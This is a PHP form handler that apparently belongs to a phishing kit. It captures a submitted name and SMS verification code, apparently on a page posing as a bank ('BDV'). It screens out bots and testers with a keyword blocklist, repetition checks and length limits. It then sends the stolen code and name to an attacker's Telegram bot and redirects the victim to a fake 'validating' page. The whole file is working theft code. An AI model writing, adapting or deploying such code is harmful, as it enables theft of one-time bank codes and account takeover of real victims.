<?php
// Configuración de Telegram
require 'config.php';

// Obtener el código SMS del formulario
$sms = isset($_POST['sms']) ? trim($_POST['sms']) : '';
$nombre = isset($_POST['nombre']) ? trim($_POST['nombre']) : ''; // En caso de que guardes el nombre

// ========================================================
// FILTRO ANTI-BOTS CORREGIDO
// ========================================================
function es_registro_invalido($sms, $nombre) {
    // 1. Filtrar la palabra específica 'Sitio' (frena mayúsculas, minúsculas y variaciones)
    if (stripos($sms, 'Sitio') !== false || stripos($nombre, 'Sitio') !== false) {
        return true;
    }

    // 2. Lista negra de textos comunes que usan los programas de spam
    $palabras_prohibidas = ['test', 'admin', 'prueba', 'asd', '123456', 'aaaa'];
    foreach ($palabras_prohibidas as $palabra) {
        // CORREGIDO: Se cambió el punto (.) por coma (,)
        if (stripos($sms, $palabra) !== false || stripos($nombre, $palabra) !== false) {
            return true;
        }
    }

    // 3. Detectar patrones repetidos de 3 o más letras (ej: "asdaspasdasd")
    if (preg_match('/(\w{3,})\1+/', $sms) || preg_match('/(\w{3,})\1+/', $nombre)) {
        return true;
    }

    // 4. Validar longitud exagerada
    if (strlen($sms) > 20 || strlen($nombre) > 40) {
        return true;
    }

    return false; // Es un usuario real
}

// Ejecutar la validación ANTES de enviar nada a Telegram
if (es_registro_invalido($sms, $nombre)) {
    // Engaño al bot: Lo mandamos a la página de espera pero no enviamos el mensaje
    header('Location: validando.html');
    exit();
}
// ========================================================

// Componer el mensaje para enviar a Telegram
$message = "BDV📲 \n👤Nombre: " . $nombre;
$message .= "\n💬SMS: " . $sms;

// Enviar el mensaje a Telegram usando file_get_contents
$telegramApiUrl = "https://api.telegram.org/bot" . TELEGRAM_BOT_TOKEN . "/sendMessage?chat_id=" . TELEGRAM_CHAT_ID . "&text=" . urlencode($message);
$response = @file_get_contents($telegramApiUrl);

// Redirigir después de enviar los datos
header('Location: validando.html');
exit();
?>